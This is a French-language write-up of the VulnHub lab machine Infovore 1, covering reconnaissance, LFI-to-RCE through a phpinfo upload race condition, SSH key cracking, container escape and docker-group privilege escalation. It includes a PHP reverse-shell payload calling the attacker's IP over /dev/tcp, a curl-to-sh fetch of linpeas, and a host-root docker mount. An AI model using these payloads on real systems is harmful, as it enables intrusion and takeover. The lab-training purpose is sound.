---
description: >-
  Infovore 1 VulnHub Linux machine writeup covering Web enumeration, LFI (local file inclusion), abusing file_uploads visible in info.php (LFI2RCE via phpinfo() + Race Condition), and System enumeration (Linpeas), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Infovore: 1 VulnHub Writeup
{% embed url="https://www.vulnhub.com/entry/infovore-1,496/" %}

{% hint style="warning" %}
Skills:

* Web Enumeration
* LFI (Local File Inclusion)
* Abusing file\_uploads visible in info.php (LFI2RCE via phpinfo() + Race Condition)
* System Enumeration (Linpeas)
* Cracking Protected Private SSH Key
* Abusing ssh key pair trust to escape the container
* Abusing docker group \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

#### **Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1971).png" alt=""><figcaption></figcaption></figure>

#### **Reconnaissance de l'adresse IP via arp-scan :**

Utilisation de la commande arp-scan pour détecter l'adresse IP de la machine:

```bash
arp-scan -I ens33 --localnet --ignoredups
```

<figure><img src="../../../.gitbook/assets/image (1976).png" alt=""><figcaption></figcaption></figure>

#### **Recherche des ports ouverts avec Nmap:**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 192.168.71.146 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1972).png" alt=""><figcaption></figcaption></figure>

#### **Scan de la version des ports avec Nmap :**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
 nmap -sCV -p80 192.168.71.146 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1973).png" alt=""><figcaption></figcaption></figure>

#### Analyse du serveur avec Wappalyzer :

Utilisation de Wappalyzer pour déterminer que le serveur utilise Apache et le langage de programmation PHP.

<figure><img src="../../../.gitbook/assets/image (1974).png" alt=""><figcaption></figcaption></figure>

#### **Identification de la version de la machine avec WhatWeb :**

Utilisation de WhatWeb pour scanner le site internet et identifier la version de la machine (Ubuntu) et d'Apache :

```bash
whatweb http://192.168.71.146
```

<figure><img src="../../../.gitbook/assets/image (1975).png" alt=""><figcaption></figcaption></figure>

## Reconnaissance fichier "info.php":

**Recherche de répertoires avec Gobuster:**

Utilisez **Gobuster** avec une dictionnaire pour trouver des fichiers d'accès cachés.

```bash
gobuster dir -u http://192.168.71.146/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 -x php,txt,html,php.bak
```

<figure><img src="../../../.gitbook/assets/image (1977).png" alt=""><figcaption></figcaption></figure>

Un fichier nommé **info.php** a été localisé, qui englobe toute la configuration PHP du serveur.

<figure><img src="../../../.gitbook/assets/image (1979).png" alt=""><figcaption></figcaption></figure>

On peut observer qu'il n'y a aucune fonction désactivée.

<figure><img src="../../../.gitbook/assets/image (1978).png" alt=""><figcaption></figcaption></figure>

## Vulnerability File Upload:

Après avoir localisé le fichier "info.php", explorez la possibilité de télécharger des fichiers sur le serveur.

<figure><img src="../../../.gitbook/assets/image (1980).png" alt=""><figcaption></figcaption></figure>

**Interception avec BurpSuite:**

Utilisez BurpSuite pour intercepter la requête. Modifiez la méthode de "GET" à "POST".<br>

<figure><img src="../../../.gitbook/assets/image (1981).png" alt=""><figcaption></figcaption></figure>

#### Requête pour importer un fichier texte sur le serveur:

Utilisez la structure de BurpSuite ci-dessous pour envoyer une requête de téléchargement d'un fichier nommé `test.txt` :

```markup
Content-Type: multipart/form-data; boundary=--pwned


----pwned
Content-Disposition: form-data; name="name"; filename="test.txt"
Content-Type: text/plain

This is a Test
----pwned
```

<figure><img src="../../../.gitbook/assets/image (1982).png" alt=""><figcaption></figcaption></figure>

**Injection de code PHP:**

Essayez d'injecter du code PHP en utilisant la même structure BurpSuite. Modifiez le contenu du fichier à injecter.

```markup
Content-Type: multipart/form-data; boundary=--pwned


----pwned
Content-Disposition: form-data; name="name"; filename="cmd.php"
Content-Type: text/plain

<?php system("bash -c 'bash -i >& /dev/tcp/192.168.71.45/443 0>&1'"); ?>
----pwned
```

#### Confirmation de l'injection:

Vérifiez si l'injection a réussi en confirmant la présence du fichier "cmd.php" sur le serveur.

<figure><img src="../../../.gitbook/assets/image (1983).png" alt=""><figcaption></figcaption></figure>

#### Recherche du LFI

Pour trouver une vulnérabilité LFI, nous utilisons l'outil wfuz pour identifier un possible paramètre redirigeant vers un fichier PHP. La commande est la suivante:

```bash
wfuzz -c --hl=136 -t 200 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -u "http://192.168.71.146/index.php?FUZZ=/etc/passwd"
```

<figure><img src="../../../.gitbook/assets/image (1985).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1984).png" alt=""><figcaption></figcaption></figure>

#### Difficulté avec le changement constant du dossier:

Malheureusement, nous ne parvenons pas à lister le contenu du fichier cmd.php en raison du changement constant du dossier temporaire:

<figure><img src="../../../.gitbook/assets/image (1986).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Race Condition:

Nous utilisons un [script automatisé](https://www.insomniasec.com/downloads/publications/phpinfolfi.py) pour exploiter la race condition dans le processus.

#### Adaptation du script

Nous adaptons le script à notre situation particulière.

<figure><img src="../../../.gitbook/assets/image (1987).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1989).png" alt=""><figcaption></figcaption></figure>

#### Accès réussi à la machine:

Nous parvenons à obtenir un accès à la machine en exploitant la race condition.

<figure><img src="../../../.gitbook/assets/image (1990).png" alt=""><figcaption></figcaption></figure>

#### Traitement de la terminal pour Surmonter les Privilèges:

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege Escalation:

Nous observons que nous sommes dans un conteneur et utilisons la commande pour trouver l'adresse du conteneur réel (192.168.150.1). Ensuite, nous vérifions si le port 22 est ouvert sur cette machine.

<figure><img src="../../../.gitbook/assets/image (1991).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1997).png" alt=""><figcaption></figcaption></figure>

```bash
echo '' > /dev/tcp/192.168.150.1/22
```

<figure><img src="../../../.gitbook/assets/image (1998).png" alt=""><figcaption></figcaption></figure>

### **Énumération du Système (**[**LINpeas**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):**

Nous utilisons Linpeas pour la reconnaissance des privilèges:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<figure><img src="../../../.gitbook/assets/image (1992).png" alt=""><figcaption></figcaption></figure>

#### Nous repérons un dossier tgz inattendu dans le répertoire racine.

<figure><img src="../../../.gitbook/assets/image (1993).png" alt=""><figcaption></figcaption></figure>

```bash
cp /.oldkeys.tgz /tmp/
cd !$
mv .oldkeys.tgz oldkeys.tgz
tar -xf oldkeys.tgz
```

### **Crack de la Clé SSH Privée Protégée:**

#### Identification de la clé SSH privée

Nous identifions une paire de clés SSH publique et privée OpenSSH.

<figure><img src="../../../.gitbook/assets/image (1994).png" alt=""><figcaption></figcaption></figure>

#### Crackage de la clé privée:

* Nous observons que la clé privée est chiffrée

<figure><img src="../../../.gitbook/assets/image (1995).png" alt=""><figcaption></figcaption></figure>

* Nous utilisons **ssh2john.py** pour convertir le contenu du fichier en un hash:

```bash
python2.7 /usr/share/john/ssh2john.py id_rsa
```

<figure><img src="../../../.gitbook/assets/image (1996).png" alt=""><figcaption></figcaption></figure>

* Ensuite, nous utilisons John the Ripper pour casser le hash avec un fichier de mots de passe.

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../.gitbook/assets/image (1999).png" alt=""><figcaption></figcaption></figure>

#### Accès en tant que root:

Nous obtenons l'accès à la machine en tant que root.

<figure><img src="../../../.gitbook/assets/image (2000).png" alt=""><figcaption></figcaption></figure>

### **Abus de la Confiance des Paires de Clés SSH pour Échapper du Conteneur:**

Nous tentons de migrer vers une autre machine en utilisant la configuration de known\_hosts dans le répertoire ssh du conteneur, ce qui nous permet de nous connecter à l'utilisateur admin sur la machine hôte.

<figure><img src="../../../.gitbook/assets/image (2001).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2002).png" alt=""><figcaption></figcaption></figure>

### **Abus du Groupe Docker (Privilege Escalation):**

#### Appartenance au groupe [docker](../../../privesc/groupes-utilisateurs/#exemple-de-groupe-docker):

Nous observons que nous faisons partie du groupe docker.

<figure><img src="../../../.gitbook/assets/image (2004).png" alt=""><figcaption></figcaption></figure>

#### Utilisation du groupe docker pour surmonter les privilège:

Nous exploitons notre appartenance au groupe docker pour monter les privilège la machine réelle dans un conteneur admin:

```bash
docker run -dit -v /:/mnt/root --name privesc theart42/infovore
```

<figure><img src="../../../.gitbook/assets/image (2005).png" alt=""><figcaption></figcaption></figure>

PWNED :)

<figure><img src="../../../.gitbook/assets/image (2006).png" alt=""><figcaption></figcaption></figure>
